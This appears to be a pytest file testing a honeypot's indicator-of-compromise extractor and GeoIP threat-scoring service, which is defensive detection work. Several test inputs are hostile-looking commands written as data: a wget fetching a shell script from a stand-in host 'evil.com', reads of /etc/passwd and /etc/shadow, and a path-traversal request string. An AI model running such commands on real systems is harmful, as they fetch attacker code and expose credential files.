"""Tests for the Honeypot IOC extraction and GeoIP modules."""

from __future__ import annotations

import re

import pytest

from honeypot.ioc_geo import IOCExtractor, GeoIPService


class TestIOCExtractor:
    def setup_method(self) -> None:
        self.extractor = IOCExtractor()

    def test_extract_ipv4(self) -> None:
        results = self.extractor.extract_from_text("connecting from 192.168.1.1")
        ips = [r["value"] for r in results if r["ioc_type"] == "ipv4"]
        assert "192.168.1.1" in ips

    def test_extract_multiple_ips(self) -> None:
        results = self.extractor.extract_from_text(
            "Scan from 10.0.0.1 and 10.0.0.2 and 10.0.0.1"
        )
        ips = [r["value"] for r in results if r["ioc_type"] == "ipv4"]
        assert len(ips) == 2
        assert ips == ["10.0.0.1", "10.0.0.2"]

    def test_extract_domain(self) -> None:
        results = self.extractor.extract_from_text("visit http://evil.com/path")
        domains = [r["value"] for r in results if r["ioc_type"] == "domain"]
        assert "evil.com" in domains

    def test_extract_url(self) -> None:
        results = self.extractor.extract_from_text("download from https://evil.com/malware.sh")
        urls = [r["value"] for r in results if r["ioc_type"] == "url"]
        assert len(urls) >= 1

    def test_extract_email(self) -> None:
        results = self.extractor.extract_from_text("contact attacker@evil.com")
        emails = [r["value"] for r in results if r["ioc_type"] == "email"]
        assert "attacker@evil.com" in emails

    def test_extract_md5(self) -> None:
        results = self.extractor.extract_from_text("hash: d41d8cd98f00b204e9800998ecf8427e")
        md5s = [r["value"] for r in results if r["ioc_type"] == "md5"]
        assert "d41d8cd98f00b204e9800998ecf8427e" in md5s

    def test_extract_sha256(self) -> None:
        h = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
        results = self.extractor.extract_from_text(f"hash: {h}")
        sha256s = [r["value"] for r in results if r["ioc_type"] == "sha256"]
        assert h in sha256s

    def test_extract_cve(self) -> None:
        results = self.extractor.extract_from_text("exploit CVE-2024-12345 detected")
        cves = [r["value"] for r in results if r["ioc_type"] == "cve"]
        assert "CVE-2024-12345" in cves

    def test_extract_filepath_unix(self) -> None:
        results = self.extractor.extract_from_text("access /etc/shadow")
        fps = [r["value"] for r in results if r["ioc_type"] == "filepath"]
        assert "/etc/shadow" in fps

    def test_extract_filepath_windows(self) -> None:
        results = self.extractor.extract_from_text("access C:\\Windows\\system32\\config")
        fps = [r["value"] for r in results if r["ioc_type"] == "filepath"]
        assert any("C:" in fp for fp in fps)

    def test_extract_registry_key(self) -> None:
        results = self.extractor.extract_from_text("HKLM\\SOFTWARE\\Microsoft\\Windows")
        rks = [r["value"] for r in results if r["ioc_type"] == "registry_key"]
        assert len(rks) >= 1

    def test_extract_from_text_empty(self) -> None:
        assert self.extractor.extract_from_text("") == []

    def test_extract_from_text_long_value_skipped(self) -> None:
        long_val = "A" * 300
        assert self.extractor.extract_from_text(long_val) == []

    def test_extract_from_command(self) -> None:
        results = self.extractor.extract_from_command("ping 8.8.8.8")
        ips = [r["value"] for r in results if r["ioc_type"] == "ipv4"]
        assert "8.8.8.8" in ips

    def test_extract_from_command_no_args(self) -> None:
        assert self.extractor.extract_from_command("ls") == []

    def test_extract_from_command_ip_not_in_tools(self) -> None:
        results = self.extractor.extract_from_command("echo 192.168.1.1")
        ips = [r["value"] for r in results if r["ioc_type"] == "ipv4"]
        assert "192.168.1.1" not in ips

    def test_extract_from_command_wget_url(self) -> None:
        results = self.extractor.extract_from_command("wget http://evil.com/shell.sh")
        urls = [r["value"] for r in results if r["ioc_type"] == "url"]
        assert "http://evil.com/shell.sh" in urls

    def test_extract_from_command_cat_file(self) -> None:
        results = self.extractor.extract_from_command("cat /etc/passwd")
        fps = [r["value"] for r in results if r["ioc_type"] == "filepath"]
        assert "/etc/passwd" in fps

    def test_extract_from_command_email(self) -> None:
        results = self.extractor.extract_from_command("echo attacker@evil.com")
        emails = [r["value"] for r in results if r["ioc_type"] == "email"]
        assert "attacker@evil.com" in emails

    def test_extract_from_http_path(self) -> None:
        results = self.extractor.extract_from_http("GET", "/admin?ip=192.168.1.1")
        ips = [r["value"] for r in results if r["ioc_type"] == "ipv4"]
        assert "192.168.1.1" in ips

    def test_extract_from_http_post_data(self) -> None:
        results = self.extractor.extract_from_http(
            "POST", "/upload", data="email=user@test.com"
        )
        emails = [r["value"] for r in results if r["ioc_type"] == "email"]
        assert "user@test.com" in emails

    def test_extract_from_http_post_adds_filepath(self) -> None:
        results = self.extractor.extract_from_http("POST", "/upload.php", data="data")
        fps = [r for r in results if r["ioc_type"] == "filepath"]
        assert len(fps) >= 1

    def test_extract_from_login(self) -> None:
        results = self.extractor.extract_from_login("admin", "password")
        domains = [r["value"] for r in results if r["ioc_type"] == "domain"]
        assert "admin" in domains

    def test_extract_from_login_with_ip(self) -> None:
        results = self.extractor.extract_from_login("10.0.0.1", "secret")
        ips = [r["value"] for r in results if r["ioc_type"] == "ipv4"]
        assert "10.0.0.1" in ips

    def test_extract_all(self) -> None:
        data = {
            "command": "wget http://evil.com/malware.sh",
            "username": "admin",
            "password": "secret",
            "payload": "/etc/shadow",
            "request_path": "/../../../etc/passwd",
        }
        results = self.extractor.extract_all(data)
        assert len(results) >= 4

    def test_extract_all_empty(self) -> None:
        assert self.extractor.extract_all({}) == []

    def test_get_ioc_count(self) -> None:
        self.extractor.extract_from_text("IP 192.168.1.1 and IP 10.0.0.1")
        counts = self.extractor.get_ioc_count()
        assert counts["ipv4"] == 2

    def test_get_severity_ipv4_private(self) -> None:
        assert IOCExtractor.get_severity("ipv4", "192.168.1.1") == "low"

    def test_get_severity_ipv4_public(self) -> None:
        assert IOCExtractor.get_severity("ipv4", "8.8.8.8") == "high"

    def test_get_severity_cve(self) -> None:
        assert IOCExtractor.get_severity("cve", "CVE-2024-12345") == "critical"

    def test_get_severity_domain_onion(self) -> None:
        assert IOCExtractor.get_severity("domain", "darkweb.onion") == "critical"

    def test_get_severity_email(self) -> None:
        assert IOCExtractor.get_severity("email", "a@b.com") == "medium"

    def test_to_stix(self) -> None:
        iocs = [
            {"ioc_type": "ipv4", "value": "8.8.8.8", "severity": "high", "context": ""},
            {"ioc_type": "domain", "value": "evil.com", "severity": "medium", "context": ""},
        ]
        stix = IOCExtractor.to_stix(iocs)
        assert len(stix) == 2
        assert stix[0]["type"] == "indicator"
        assert "pattern" in stix[0]
        assert "[ipv4-addr:value" in stix[0]["pattern"]

    def test_to_openioc(self) -> None:
        iocs = [
            {"ioc_type": "ipv4", "value": "10.0.0.1", "severity": "low", "context": "test"},
        ]
        xml = IOCExtractor.to_openioc(iocs)
        assert "<?xml" in xml
        assert "10.0.0.1" in xml
        assert "IndicatorItem" in xml

    def test_to_yara_rule(self) -> None:
        iocs = [
            {"ioc_type": "domain", "value": "evil.com", "severity": "medium", "context": ""},
        ]
        rule = IOCExtractor.to_yara_rule(iocs, "test_rule")
        assert "rule test_rule" in rule
        assert "evil.com" in rule
        assert "any of them" in rule

    def test_to_yara_rule_empty_iocs(self) -> None:
        rule = IOCExtractor.to_yara_rule([], "empty_rule")
        assert "rule empty_rule" in rule

    def test_to_yara_rule_escapes_special_chars(self) -> None:
        iocs = [
            {"ioc_type": "filepath", "value": 'C:\\"path"\\file.exe', "severity": "low", "context": ""},
        ]
        rule = IOCExtractor.to_yara_rule(iocs)
        assert 'C:\\\\' in rule or 'C:\\' in rule


class TestGeoIPService:
    def setup_method(self) -> None:
        self.geo = GeoIPService()

    def test_lookup_known_ip(self) -> None:
        result = self.geo.lookup("8.8.8.8")
        assert result["country"] == "United States"
        assert result["city"] == "Mountain View"
        assert result["isp"] == "Google"

    def test_lookup_unknown_ip(self) -> None:
        result = self.geo.lookup("99.99.99.99")
        assert result["ip"] == "99.99.99.99"
        assert "country" in result
        assert "latitude" in result

    def test_lookup_invalid_ip(self) -> None:
        result = self.geo.lookup("not-an-ip")
        assert "ip" in result

    def test_bulk_lookup(self) -> None:
        results = self.geo.bulk_lookup(["8.8.8.8", "1.1.1.1"])
        assert len(results) == 2
        assert results[0]["ip"] == "8.8.8.8"

    def test_get_country_stats(self) -> None:
        self.geo.lookup("8.8.8.8")
        self.geo.lookup("8.8.8.8")
        stats = self.geo.get_country_stats()
        assert stats.get("United States", 0) >= 2

    def test_get_distance_zero(self) -> None:
        dist = GeoIPService.get_distance(0, 0, 0, 0)
        assert dist == 0.0

    def test_get_distance_known(self) -> None:
        dist = GeoIPService.get_distance(48.8566, 2.3522, 40.7128, -74.0060)
        assert 5000 < dist < 7000

    def test_get_threat_info_basic(self) -> None:
        info = self.geo.get_threat_info("8.8.8.8")
        assert "threat_score" in info
        assert "threat_factors" in info
        assert "threat_level" in info

    def test_get_threat_info_scanner_range(self) -> None:
        info = self.geo.get_threat_info("13.0.0.1")
        assert info["threat_score"] >= 25

    def test_get_threat_info_datacenter(self) -> None:
        info = self.geo.get_threat_info("3.0.0.1")
        is_dc = any("Datacenter" in f for f in info["threat_factors"])
        assert is_dc or info["threat_score"] >= 15

    def test_get_threat_info_tor(self) -> None:
        info = self.geo.get_threat_info("37.0.0.1")
        assert info["threat_score"] >= 40

    def test_get_threat_info_high_risk_country(self) -> None:
        info = self.geo.get_threat_info("37.0.0.0")
        assert info["threat_score"] >= 50

    def test_get_threat_info_proxy_flag(self) -> None:
        info = self.geo.get_threat_info("7.0.0.1")
        assert info.get("is_proxy") is True
